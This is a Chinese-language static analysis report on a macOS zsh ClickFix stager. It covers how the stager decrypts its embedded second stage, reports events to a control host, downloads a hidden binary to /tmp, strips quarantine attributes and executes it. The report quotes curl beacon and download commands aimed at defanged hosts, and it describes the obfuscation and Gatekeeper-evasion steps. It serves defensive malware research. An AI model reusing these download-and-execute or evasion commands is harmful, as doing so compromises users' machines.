---
title: "恶意样本分析：Unattributed macOS ClickFix stager（other · zsh · 848c85bb）"
published: 2026-11-29
draft: false
description: "恶意（置信度低）：Unattributed macOS ClickFix stager · downloader/dropper · 难度 medium · 纯静态分析"
tags: ["downloader","dropper","Script"]
behaviors: ["downloader","dropper"]
formats: ["Script"]
verdict: "恶意"
confidence: "低"
analysisMethod: "纯静态分析"
category: "恶意样本日报"
lang: "zh"
---

> [!WARNING]
> **判定：恶意** · 家族 **Unattributed macOS ClickFix stager**（存疑） · 置信度 **低**
> 
> 别名：macOS ClickFix 投放器、AMOS/MacSync 候选（未证实）
> 
> 该文件为 macOS zsh 投放器。内置的六段十六进制数据经 MD5('10887') 派生密钥、AES-128-CTR 解密并 gunzip 后得到第二层脚本，脚本会向 shelter51[.]com 上报执行事件、从 post-49[.]com 下载隐藏可执行文件到 /tmp/.ahu6mixj、清除扩展属性后赋予执行权限并直接运行。解密过程可复现且第二层内容完整可读，属于样本自身逻辑的直接证据。

## 速览

| 项目 | 内容 |
|:--|:--|
| 家族 | **Unattributed macOS ClickFix stager** · 别名 macOS ClickFix 投放器、AMOS/MacSync 候选（未证实） · _存疑_ |
| 置信度 | **低** |
| 行为类 | downloader · dropper |
| 难度 | medium |
| 首次出现 | 2026-11-28 06:38:34 |
| 分析方法 | 纯静态分析 |
| 来源 | [MalwareBazaar](https://bazaar.abuse.ch/sample/848c85bbc2f1753b9e156b378cd21e57b483b31f3423feca7362faa222a6be0b/) |

## 攻击链

<svg viewBox="0 0 720 302" width="100%" role="img" aria-label="攻击链概览" xmlns="http://www.w3.org/2000/svg" style="font-family:inherit;font-size:13px;line-height:1.2">
<defs><marker id="acArrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse"><path d="M0,0 L10,5 L0,10 z" fill="currentColor" fill-opacity="0.55"/></marker></defs>
<line x1="26" y1="34" x2="26" y2="234" stroke="currentColor" stroke-opacity="0.22" stroke-width="2"/>
<circle cx="26" cy="34" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="39" fill="currentColor" font-weight="600" font-size="13.5">解密内置第二层</text>
<text x="470" y="39" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1027</text>
<text x="613" y="38" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">静态</text>
<circle cx="26" cy="84" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="89" fill="currentColor" font-weight="600" font-size="13.5">执行解密脚本</text>
<text x="470" y="89" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1059.004</text>
<text x="613" y="88" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">静态</text>
<circle cx="26" cy="134" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="139" fill="currentColor" font-weight="600" font-size="13.5">上报粘贴事件</text>
<text x="470" y="139" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1071.001</text>
<text x="613" y="138" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">静态</text>
<circle cx="26" cy="184" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="189" fill="currentColor" font-weight="600" font-size="13.5">下载隐藏载荷</text>
<text x="470" y="189" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1105</text>
<text x="613" y="188" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">静态</text>
<circle cx="26" cy="234" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="239" fill="currentColor" font-weight="600" font-size="13.5">清除扩展属性</text>
<text x="470" y="239" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1553.001</text>
<text x="613" y="238" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">静态</text>
</svg>

## 样本标识

| 项目 | 值 |
|:--|:--|
| SHA-256 | `848c85bbc2f1753b9e156b378cd21e57b483b31f3423feca7362faa222a6be0b` |
| MD5 | _未记录_ |
| 大小 | 2,690 字节（2.6 KB） |
| 类型 | other · `zsh` |

## 行为分析

共 **9** 条行为，每条都挂了证据，且全部静态可得。

### 1. 解密内置第二层

`T1027` · 置信度 **高** · 静态

把六段看似配置的十六进制串拼接后，以 MD5('10887') 为密钥、全零 IV 做 AES-128-CTR 解密，再经 gunzip 还原出 1651 字节的第二层 zsh 脚本。

> **证据**：第一位脚本 off=2384 组装 _blob，off=2487 计算 _k，off=2523 执行 openssl enc -d -aes-128-ctr -K "$_k" -iv 0...0 | gunzip；解密结果 gzip 魔数 1f8b 有效
> 
> **来源**：`ev-000001` · `ev-000003`

### 2. 执行解密脚本

`T1059.004` · 置信度 **高** · 静态

将解密得到的第二层文本通过管道交给 /bin/zsh 解释执行，形成脚本内二次执行链。

> **证据**：第一位脚本 off=2661：print -r -- "$_r" | /bin/zsh
> 
> **来源**：`ev-000001`

### 3. 上报粘贴事件

`T1071.001` · 置信度 **高** · 静态

脚本启动后立即向 shelter51[.]com 的指标接口 POST，携带 user 与 BuildID 自定义头，事件名为 pasted，用于告知投放方脚本已被粘贴执行。

> **证据**：第二层 off=354：curl -fsS -4 --connect-timeout 5 --max-time 10 -X POST -H 'user: AgJv...' -H 'BuildID: AgIW...' hxxps://shelter51[.]com/api/metrics/run?event=pasted，输出重定向到 /dev/null 并后台运行
> 
> **来源**：`ev-000002` · `ev-000003`

### 4. 下载隐藏载荷

`T1105` · 置信度 **高** · 静态

使用 curl 从 post-49[.]com 的 /f/9ksbxnvwoj7pts0uxop4sa/01pemlfd 下载文件，先写入 /tmp/.ahu6mixj.$$，再重命名为隐藏点文件 /tmp/.ahu6mixj。

> **证据**：第二层 off=1278：curl -fsSL -o ${w3xlet} ${v0rbyw}，其中 ${w3xlet}=/tmp/.ahu6mixj.$$、${v0rbyw}=hxxps://post-49[.]com/f/9ksbxnvwoj7pts0uxop4sa/01pemlfd，随后 mv 至 /tmp/.ahu6mixj
> 
> **来源**：`ev-000002` · `ev-000003`

### 5. 清除扩展属性

`T1553.001` · 置信度 **高** · 静态

对下载文件执行 xattr -c，删除包括隔离属性在内的全部扩展属性，削弱 macOS Gatekeeper 对下载文件的拦截。

> **证据**：第二层 off=1198 定义 ufs63="xattr"，off=1278 调用 ${ufs63} -c ${yx2m58}
> 
> **来源**：`ev-000002`

### 6. 赋权并启动载荷

`T1222.002` · 置信度 **高** · 静态

对隐藏载荷执行 chmod +x 后直接运行，使下载的二进制在同一脚本会话内被执行。

> **证据**：第二层 off=1238 定义 jhv6e="chmod"，off=1278：${jhv6e} +x ${yx2m58} && { ... } && ${yx2m58}
> 
> **来源**：`ev-000002`

### 7. 以点文件驻留临时目录

`T1036.005` · 置信度 **高** · 静态

下载文件最终落在 /tmp/.ahu6mixj，使用点前缀隐藏文件名，降低用户与常规巡检的可见性。

> **证据**：第二层 off=1032 与 off=1121 分别拼接 /tmp/.ahu6mixj.$$ 与 /tmp/.ahu6mixj，off=1278 重命名到位
> 
> **来源**：`ev-000002`

### 8. 上报投放完成事件

`T1071.001` · 置信度 **高** · 静态

在下载并赋权成功后再次向 shelter51[.]com POST，事件名为 stager，并携带第二组 user 与 BuildID 标识，向投放方反馈载荷已落地。

> **证据**：第二层 off=1278：下载链成功后 curl -X POST -H 'user: AgLO...' -H 'BuildID: AgKM...' hxxps://shelter51[.]com/api/metrics/run?event=stager
> 
> **来源**：`ev-000002` · `ev-000003`

### 9. 八进制混淆命令

`T1027.010` · 置信度 **高** · 静态

curl、xxd、openssl、gunzip、xattr、chmod 等命令名与 URL 均以八进制转义保存在随机的短变量中，运行时才由 printf 还原，以规避字符串检测和人工阅读。

> **证据**：第一位脚本 off=917-1026 定义 u5bq3/eqxpd/u211n/hqbzm；第二层 off=97、578、811、1032、1121、1198、1238 均为 printf 八进制转义
> 
> **来源**：`ev-000001` · `ev-000002`


## IOC（已去武器化）

### 网络

:::caution
**待动态验证**：上述地址为静态分析所得，分析环境网络隔离下未观察到成功的连接或会话，真实 C2 的响应与下发内容仍未知。
:::

| 类型 | 值 | 端口 | 角色 | 证据来源 | 动态观测 |
|:--|:--|--:|:--|:--|:--|
| http | `hxxps://shelter51[.]com/api/metrics/run?event=pasted` | 443 | panel | 静态 | ⏳ 未观测 |
| http | `hxxps://shelter51[.]com/api/metrics/run?event=stager` | 443 | panel | 静态 | ⏳ 未观测 |
| http | `hxxps://post-49[.]com/f/9ksbxnvwoj7pts0uxop4sa/01pemlfd` | 443 | download | 静态 | ⏳ 未观测 |

### 主机

**落地路径**

- `/tmp/.ahu6mixj.$$`
- `/tmp/.ahu6mixj`
- `/tmp/qxwihu.*`

### 配置

| 键 | 值 | 必需 | 证据来源 |
|:--|:--|:--|:--|
| `c2_hosts` | `shelter51[.]com; post-49[.]com` | 是 | 静态 |
| `c2_port` | `443` | 是 | 静态 |
| `c2_uri` | `/api/metrics/run?event=pasted; /api/metrics/run?event=stager; /f/9ksbxnvwoj7pts0uxop4sa/01pemlfd` | 是 | 静态 |
| `encryption_algo` | `AES-128-CTR (IV=0) + gzip` | 是 | 静态 |
| `key_derivation` | `MD5(str(((7+240)*(6+36))%70001+513)) = MD5('10887') = 96337d2cb0f87a553196fd9ec2cc66a8` | 是 | 静态 |
| `stage2_sha256` | `5f879515b2ee9d25a7bb244434945d0eac368f29eeb44629a28ae26ccc0fd856` | 否 | 静态 |
| `stage2_path` | `/tmp/.ahu6mixj` | 是 | 静态 |
| `payload_filename` | `01pemlfd` | 是 | 静态 |
| `http_header_user` | `AgJvFvGVxR8f6FcAIxqPJi3QsHxs6nooCgEt-iYqRBMvYAOJo4pb (event=pasted); AgLOkskAeEOEjV9uCvWmk3zhmQjsMYB0wrooWLaCD4PBqb5f2qmi (event=stager)` | 否 | 静态 |
| `http_header_buildid` | `AgIWOQz0rDPfUNjOKeCe5XDKMcEaS_W7vofeZjJMWlWc (event=pasted); AgKM9xsLUCKF5pUlwpfOAQVcCMVJd985_x9uhHs7eP8h (event=stager)` | 否 | 静态 |

## 不应误判

:::important
以下结论**容易被误判**，引用本报告时请注意。

- 不能断言最终载荷是窃密、勒索或后门程序——第三阶段文件 01pemlfd 未随样本提供，无法验证其类型与功能。
- 不能声称样本已经实际外联或已下载/执行载荷——本次为纯静态分析与离线解密，未运行样本本体。
- 不能把 shelter51[.]com 认定为唯一 C2 或数据回传端点——脚本对其的使用仅为 /api/metrics/run 事件上报，实际载荷来源是 post-49[.]com。
- 不能把该样本称为 Windows PE 恶意程序——脚本面向 macOS 的 /bin/zsh、xattr 与 /tmp 路径。
:::

## 分析方法与局限

| 项目 | 内容 |
|:--|:--|
| 分析方法 | 纯静态分析 |
| 脱壳 | 否 |

**局限与待验证**

1. 纯静态档位，未执行样本；没有运行时进程、网络或文件行为可佐证。
2. 第二层脚本引用的 01pemlfd 未取得，无法分析最终载荷的格式、家族、持久化与窃密/加密行为。
3. 未查询 shelter51[.]com 与 post-49[.]com 的解析记录、证书与历史情报，C2 归属仅来自脚本硬编码。
4. user/BuildID 头为 Base64URL 编码的 33/39 字节二进制标识，字段语义未进一步解释。
5. 解密结果依赖 macOS 自带 md5/openssl/xxd/gunzip 的命令行语义；已在离线环境用独立实现复现，并通过 gzip 校验与脚本语法检查确认。

## 证据索引

<details>
<summary>展开 3 条工具证据</summary>

| 证据 ID | 工具 | 摘要 |
|:--|:--|:--|
| `ev-000001` | 字符串提取 | 第一位 zsh 的字符串与字节偏移：32 条 ASCII，含 _blob 组装、AES 解密管道与 print \| /bin/zsh 执行点。 |
| `ev-000002` | 字符串提取 | 解密后第二层 zsh 的字符串与字节偏移：16 条 ASCII，含两次指标上报、下载、xattr、chmod 与执行链。 |
| `ev-000003` | evidence.record | 离线解密脚本结果：密钥 MD5('10887')、AES-128-CTR 零 IV、gunzip 得到第二层 sha256 5f8795...，并机械解码出三条 HTTPS URL 与两个 /tmp 路径。 |

</details>

---

_本报告样本不公开，IOC 已去武器化，仅供安全研究。_
